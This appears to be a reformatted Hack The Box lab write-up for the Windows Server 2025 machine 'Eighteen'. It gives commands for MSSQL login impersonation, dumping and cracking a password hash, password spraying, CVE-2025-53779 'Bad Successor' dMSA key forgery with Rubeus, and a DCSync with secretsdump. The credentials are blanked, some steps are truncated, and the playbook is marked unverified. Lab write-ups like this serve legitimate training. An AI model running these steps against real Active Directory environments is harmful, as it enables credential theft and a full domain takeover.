# Eighteen

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5597A2BB92669ECB`
> Repository: momenbasel/htb-writeups
> Original path: machines/hard/Eighteen/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/Eighteen/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** hard

## Description

Eighteen is a Windows Server 2025 assume-breach scenario starting with valid MSSQL credentials. The attack uses MSSQL login impersonation (EXECUTE AS LOGIN) to access a FinancePlanner database where the web admin's password is stored as a Werkzeug PBKDF2-SHA256 hash. The cracked password sprays positively against another domain user with WinRM rights. Privilege escalation abuses the "Bad Successor" (CVE-2025-53779) vulnerability - a flaw in delegated Managed Service Account (dMSA) migration on Windows Server 2025 that allows forging keys to impersonate Domain Admin.

## Concept

Eighteen is a Windows Server 2025 assume-breach scenario starting with valid MSSQL credentials. The attack uses MSSQL login impersonation (EXECUTE AS LOGIN) to access a FinancePlanner database where the web admin's password is stored as a Werkzeug PBKDF2-SHA256 hash. The cracked password sprays positively against another domain user with WinRM rights. Privilege escalation abuses the "Bad Successor" (CVE-2025-53779) vulnerability - a flaw in delegated Managed Service Account (dMSA) migration on Windows Server 2025 that allows forging keys to impersonate Domain Admin.

## Objective

Reproduce the documented solution for Eighteen and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/5 snippets parsed; none executed.

## Indicators

- MSSQL EXECUTE AS LOGIN impersonation (sysadmin or IMPERSONATE privilege)
- Werkzeug PBKDF2-SHA256 hash format recognition + hashcat -m 10900
- Password spray with NXC / kerbrute targeting WinRM (port 5985)
- CVE-2025-53779 "Bad Successor" - dMSA migration key forgery (Windows Server 2025)
- dMSA inheritance / msDS-DelegatedMSAState abuse
- Pure Kerberos lateral movement

## Tools

hashcat, crackmapexec, impacket, evil-winrm

## Phases

### recon: 1. Recon & Assumed Breach Entry

Given creds: eighteen.htb\: and MSSQL access to dc01.eighteen.htb:1433.

```bash
impacket-mssqlclient eighteen.htb/:''@dc01.eighteen.htb -windows-auth
```

### analysis: 2. MSSQL Login Impersonation

Enumerate impersonatable logins: Switch DB:

Documented artifact:
SELECT name, type_desc FROM sys.server_principals;
SELECT b.name FROM sys.server_permissions a
JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';
-- -> sa, finance_app
EXECUTE AS LOGIN = 'finance_app';
SELECT SYSTEM_USER;

### analysis: 2. MSSQL Login Impersonation (command 2)

Enumerate impersonatable logins: Switch DB:

Documented artifact:
USE FinancePlanner;
SELECT username, password_hash FROM admins;
-- admin : pbkdf2:sha256:600000$$

### analysis: 5. CVE-2025-53779 - Bad Successor (dMSA Migration)

On Windows Server 2025, the dMSA (delegated MSA) migration flow has a logic flaw: an attacker with CreateChild rights on an OU (or specific ACLs over a dMSA object) can: 1. Create or modify a dMSA pointing to a privileged predecessor 2. Trigger a migration sequence that forges the new dMSA's keys based on the predecessor's identity 3. The KDC then issues TGTs honoring the predecessor's group memberships - including Domain Admins With Domain Admin PAC, run DCSync:

```bash
# Verify ACL position
Get-ACL "AD:CN=dmsa1,CN=Managed Service Accounts,DC=eighteen,DC=htb" | fl
# Trigger migration / set msDS-DelegatedMSAState
Set-ADComputer dmsa1 -Replace @{ "msDS-DelegatedMSAState" = 2 }
# Request TGT for the dMSA - inherits predecessor's PAC
Rubeus.exe asktgt /user:dmsa1$ /aes256: /domain:eighteen.htb /dc:dc01.eighteen.htb /ptt
```

### analysis: 5. CVE-2025-53779 - Bad Successor (dMSA Migration) (command 2)

On Windows Server 2025, the dMSA (delegated MSA) migration flow has a logic flaw: an attacker with CreateChild rights on an OU (or specific ACLs over a dMSA object) can: 1. Create or modify a dMSA pointing to a privileged predecessor 2. Trigger a migration sequence that forges the new dMSA's keys based on the predecessor's identity 3. The KDC then issues TGTs honoring the predecessor's group memberships - including Domain Admins With Domain Admin PAC, run DCSync:

```bash
impacket-secretsdump eighteen.htb/dmsa1\$@dc01.eighteen.htb -k -no-pass
```

## Lessons Learned

- Windows Server 2025 dMSA is a brand-new attack surface; "Bad Successor" turned a migration feature into a credential-forgery primitive within months of GA.
- MSSQL IMPERSONATE permissions are routinely over-granted - always enumerate sys.server_permissions post-foothold.
- Werkzeug is recognisable by the pbkdf2:sha256:$$ literal prefix - hashcat -m 10900.
- Password reuse across DB and AD remains the #1 pivot vector in 2026.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/hard/Eighteen/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/hard/Eighteen/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
